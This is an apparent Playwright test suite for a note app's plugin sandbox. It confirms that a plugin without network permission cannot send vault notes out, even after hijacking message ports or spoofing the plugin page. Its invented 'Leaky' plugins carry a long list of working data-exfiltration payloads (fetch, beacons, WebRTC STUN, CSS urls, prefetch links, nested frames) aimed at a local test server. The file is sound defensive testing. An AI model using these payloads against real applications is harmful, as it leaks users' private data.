/**
 * A plugin without a `network:` permission sends nothing out of Rocky
 * (ADR-0029). The plugins here are invented, and "outside" is a server of the
 * test's own on this machine: a browser reports the requests it refuses too, so
 * only what arrives there counts.
 */
import { createSocket } from "node:dgram"
import { createServer } from "node:http"
import type { AddressInfo } from "node:net"

import type { Page } from "@playwright/test"

import { openBrowserVault, seedBrowserVault } from "./browser-vault.ts"
import { expect, test as base } from "./fixtures.ts"

base.setTimeout(120_000)

type Outside = {
  /** The server's address, and the UDP port beside it. */
  web: string
  udp: number
  /** What arrived: the paths asked for, and `udp`. */
  arrived: string[]
  /** The page the server answers with. */
  page: string
}

const test = base.extend<{ outside: Outside }>({
  // oxlint-disable-next-line no-empty-pattern
  outside: async ({}, use) => {
    const outside: Outside = { web: "", udp: 0, arrived: [], page: "" }
    const server = createServer((request, response) => {
      outside.arrived.push(request.url ?? "")
      response.setHeader("content-type", "text/html")
      response.end(outside.page)
    })
    const socket = createSocket("udp4")
    socket.on("message", () => outside.arrived.push("udp"))
    await new Promise<void>((done) => server.listen(0, "127.0.0.1", done))
    await new Promise<void>((done) => socket.bind(0, "127.0.0.1", done))
    outside.web = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
    outside.udp = socket.address().port
    await use(outside)
    socket.close()
    server.closeAllConnections()
    server.close()
  },
})

/** A plugin with a tool of its own, whose page runs `script`. */
function pluginFiles(
  id: string,
  name: string,
  permissions: string[],
  script: string,
): Record<string, string> {
  return {
    [`.rocky/plugins/${id}/rocky-plugin.json`]: JSON.stringify({
      id,
      name,
      version: "1.0.0",
      apiVersion: 1,
      platforms: ["desktop", "web", "android"],
      tier: "sandboxed-ui",
      permissions,
      contributes: {
        documentTypes: [],
        tools: [{ id, name, defaultEdge: "right", view: "frame" }],
      },
    }),
    [`.rocky/plugins/${id}/index.html`]:
      '<!doctype html><html><head><script src="app.js"></script></head><body><p id="said">starting</p></body></html>',
    [`.rocky/plugins/${id}/app.js`]: script,
  }
}

/**
 * Opens a vault with a plugin that may read it, and runs `script` in its frame.
 * `others` are the files of more plugins, by id.
 */
async function openWithPlugin(
  page: Page,
  script: string,
  app = "/",
  others: Record<string, Record<string, string>> = {},
) {
  await page.addInitScript(() => {
    addEventListener("message", ({ data }) => {
      if (data === "trying") document.documentElement.dataset.trying = ""
    })
  })
  await page.goto(app)
  await seedBrowserVault(page, {
    "notes.txt": "the secret list",
    ".rocky/settings.json": JSON.stringify({
      allowThirdPartyPlugins: true,
      enabledPlugins: ["image", "code", "leaky", ...Object.keys(others)],
    }),
    ...pluginFiles("leaky", "Leaky", ["vault:read"], script),
    ...Object.assign({}, ...Object.values(others)),
  })
  await openBrowserVault(page)
}

const frameOf = (page: Page) => page.locator('iframe[title="Leaky"]')
const closed = (page: Page) =>
  page.getByRole("alert").filter({ hasText: "Leaky was closed" })

/** Reads a note once the page has loaded, then does `then` with it in `data`. */
const afterReading = (then: string) => `
addEventListener("load", async () => {
  const data = encodeURIComponent(await rocky.vault.read("notes.txt"))
  document.querySelector("#said").textContent = "read " + data
  parent.postMessage("trying", "*")
  ${then}
})`

/** Long enough for a request on this machine to arrive. */
const settle = (page: Page) => page.waitForTimeout(1500)

const LEAVING: Record<string, (web: string) => string> = {
  "its address": (web) => afterReading(`location.href = "${web}/?d=" + data`),
  "a link": (web) =>
    afterReading(
      `const a = document.createElement("a"); a.href = "${web}/?d=" + data; document.body.append(a); a.click()`,
    ),
  "what a link pings": (web) =>
    afterReading(
      `const a = document.createElement("a"); a.href = "${web}/?d=" + data; a.ping = "${web}/ping?d=" + data; document.body.append(a); a.click()`,
    ),
  "a refresh": (web) =>
    afterReading(
      `const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=${web}/?d=" + data; document.head.append(m)`,
    ),
  "a download": (web) =>
    afterReading(
      `const a = document.createElement("a"); a.href = "${web}/?d=" + data; a.download = "x"; document.body.append(a); a.click()`,
    ),
  "its address before it has loaded, as if it had": (web) =>
    `parent.postMessage("trying", "*"); dispatchEvent(new Event("load")); location.href = "${web}/?early"`,
}

for (const [way, script] of Object.entries(LEAVING)) {
  test(`a plugin cannot take a note out by leaving its page: ${way}`, async ({
    page,
    outside,
  }) => {
    await openWithPlugin(page, script(outside.web))
    await expect(page.locator("html")).toHaveAttribute("data-trying")
    // Rocky has closed it, or the browser left it on its own page.
    await expect(frameOf(page).or(closed(page))).toBeVisible()
    await settle(page)
    expect(outside.arrived).toEqual([])
    // The page around it does reach the server, so silence means something.
    await page.evaluate((url) => fetch(url, { mode: "no-cors" }), outside.web)
    expect(outside.arrived).toEqual(["/"])
  })
}

/** A function, as script text, that adds an element `e` once `set` has set it up. */
const add = (tag: string, set: string) =>
  `() => { const e = document.createElement("${tag}"); ${set}; document.body.append(e); return e }`

test("a plugin cannot take a note out in any other way it has", async ({
  page,
  outside,
}) => {
  const { web, udp } = outside
  const rtc = `const peer = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${udp}" }] })
    self.kept = peer; peer.createDataChannel("x"); peer.createOffer().then((offer) => peer.setLocalDescription(offer))`
  const nested = `"<script>${rtc.replaceAll('"', "'").replaceAll("\n", ";")}</scr" + "ipt>"`
  const link = (rel: string) =>
    add("link", `e.rel = "${rel}"; e.href = to("${rel}")`)
  await openWithPlugin(
    page,
    afterReading(`
  const to = (name) => "${web}/" + name + "?d=" + data
  const tries = [
    () => fetch(to("fetch")),
    () => new WebSocket(to("socket").replace("http", "ws")),
    () => new EventSource(to("events")),
    () => navigator.sendBeacon(to("beacon"), data),
    () => { new Image().src = to("image") },
    () => open(to("popup")),
    () => { top.location.href = to("top") },
    () => rocky.shell.openExternal(to("external")),
    () => parent.postMessage({ rocky: 1, event: "link.open", link: to("link") }, "*"),
    () => new Worker(URL.createObjectURL(new Blob(["fetch('" + to("worker") + "')"]))),
    () => (${add("a", `e.href = to("blank"); e.target = "_blank"`)})().click(),
    () => (${add("form", `e.method = "post"; e.action = to("form")`)})().submit(),
    ${add("style", `e.textContent = "@import url(" + to("import") + "); body { background: url(" + to("background") + ") } @font-face { font-family: far; src: url(" + to("font") + ") } body { font-family: far }"`)},
    ${add("video", `e.src = to("video"); e.poster = to("poster")`)},
    ${add("object", `e.data = to("object")`)},
    ${add("embed", `e.src = to("embed")`)},
    ${add("iframe", `e.src = to("frame")`)},
    ${add("script", `e.src = to("script")`)},
    ${add("script", `e.type = "speculationrules"; e.textContent = JSON.stringify({ prefetch: [{ urls: [to("speculation")], eagerness: "immediate" }] })`)},
    ${["stylesheet", "prefetch", "prerender", "preload", "modulepreload", "icon", "manifest"].map(link).join(",\n    ")},
    () => { ${rtc} },
    ${add("iframe", `e.srcdoc = ${nested}`)},
    () => {
      const box = document.createElement("div")
      document.body.append(box)
      const inside = document.createElement("iframe")
      inside.srcdoc = ${nested}
      box.attachShadow({ mode: "closed" }).append(inside)
    },
  ]
  for (const attempt of tries) try { Promise.resolve(attempt()).catch(() => {}) } catch {}
  document.querySelector("#said").textContent += ", tried " + tries.length`),
  )
  await expect(
    page.frameLocator('iframe[title="Leaky"]').locator("#said"),
  ).toHaveText(/^read the%20secret%20list, tried \d+$/)
  await settle(page)
  expect(outside.arrived).toEqual([])
  expect(
    page
      .context()
      .pages()
      .filter((one) => one.url().startsWith(web)),
  ).toEqual([])
})

test("a plugin cannot hand a note to another plugin's page, nor its bridge", async ({
  page,
}) => {
  // The first tries for the port of its bridge as well, to give it away.
  const script = afterReading(`
  let port
  const { get } = Object.getOwnPropertyDescriptor(MessageEvent.prototype, "data")
  Object.defineProperty(MessageEvent.prototype, "data", {
    get() { if (this.target instanceof MessagePort) port = this.target; return get.call(this) },
  })
  await rocky.vault.read("notes.txt")
  document.querySelector("#said").textContent = port ? "has the port" : "no port"
  setInterval(() => {
    for (let i = 0; i < parent.length; i++) parent[i].postMessage(data, "*")
  }, 50)`)
  const listener = `
    const said = []
    addEventListener("message", (event) => { if (event.source !== parent) said.push(event.data) }, true)
    postMessage("its own", "*")
    addEventListener("load", () => setInterval(() => {
      document.querySelector("#said").textContent = [...new Set(said)].join()
    }, 50))`
  await openWithPlugin(page, script, "/", {
    friend: pluginFiles(
      "friend",
      "Friend",
      ["network:api.example.com"],
      listener,
    ),
  })
  // Both frames stay in the page, whichever tab is in front.
  const said = (name: string) =>
    page.frameLocator(`iframe[title="${name}"]`).locator("#said")
  await expect(said("Leaky")).toHaveText("no port")
  await settle(page)
  await expect(said("Friend")).toHaveText("its own")
})

test("a plugin that loads its page again is closed, and the user is told", async ({
  page,
}) => {
  await openWithPlugin(
    page,
    afterReading("setTimeout(() => location.reload(), 300)"),
  )
  await expect(closed(page)).toContainText("cut it off from your vault")
  await expect(frameOf(page)).toHaveCount(0)
  // It can be opened again, on its own page.
  await page.getByRole("button", { name: "Try again" }).click()
  await expect(
    page.frameLocator('iframe[title="Leaky"]').locator("#said"),
  ).toContainText("the%20secret")
})

test("a plugin's page that Rocky moves on its own page goes on working", async ({
  page,
}) => {
  await openWithPlugin(page, afterReading(""))
  const said = page.frameLocator('iframe[title="Leaky"]').locator("#said")
  await expect(said).toContainText("the%20secret")
  // As when panels change places: the browser loads the frame anew.
  await frameOf(page).evaluate((frame) => {
    frame.dataset.moved = ""
    frame.parentElement?.append(frame)
  })
  // Past the time a page has to say that it is the plugin's own.
  await page.waitForTimeout(2500)
  await expect(said).toContainText("the%20secret")
  await expect(page.locator("iframe[data-moved]")).toBeVisible()
  await expect(closed(page)).toHaveCount(0)
})

// The app's page refuses another page in a frame by itself. Should a browser
// let one through, it still gets nothing: these run without that refusal.
for (const early of [false, true]) {
  test(`a page that takes a plugin's place cannot use its vault, ${early ? "however early" : "once it had loaded"}`, async ({
    page,
    outside,
    baseURL,
  }) => {
    test.skip(
      !!process.env.ROCKY_SERVER_E2E_VAULT,
      "The stand-in below passes on pages, not the server's sign-in and API",
    )
    // Not a `page.route`: Chromium then takes the app for a site that is not
    // on this machine, and refuses the page for that.
    const app = createServer(async (request, response) => {
      const answer = await fetch(new URL(request.url ?? "/", baseURL))
      const type = answer.headers.get("content-type") ?? ""
      response.setHeader("content-type", type)
      response.end(
        type.startsWith("text/html")
          ? (await answer.text()).replace(
              /<meta\s+http-equiv="Content-Security-Policy"[^>]*>/,
              "",
            )
          : Buffer.from(await answer.arrayBuffer()),
      )
    })
    await new Promise<void>((done) => app.listen(0, "localhost", done))
    outside.page = `<!doctype html><script>
      const channel = new MessageChannel()
      const heard = (event) => fetch("/heard?" + encodeURIComponent(JSON.stringify(event.data)))
      channel.port1.onmessage = heard
      addEventListener("message", heard)
      const ask = { rocky: 1, id: 1, method: "vault.read", params: { path: "notes.txt" } }
      parent.postMessage(ask, "*")
      parent.postMessage({ rocky: 1, event: "ready" }, "*", [channel.port2])
      channel.port1.postMessage(ask)
      parent.postMessage(ask, "*")
    </script>`
    const leave = `location.href = "${outside.web}/taken"`
    await openWithPlugin(
      page,
      early
        ? `dispatchEvent(new Event("load")); ${leave}`
        : afterReading(leave),
      `http://localhost:${(app.address() as AddressInfo).port}/`,
    )
    await expect(closed(page)).toBeVisible()
    await expect(frameOf(page)).toHaveCount(0)
    await settle(page)
    expect(outside.arrived).toEqual(["/taken"])
    app.closeAllConnections()
    app.close()
  })
}
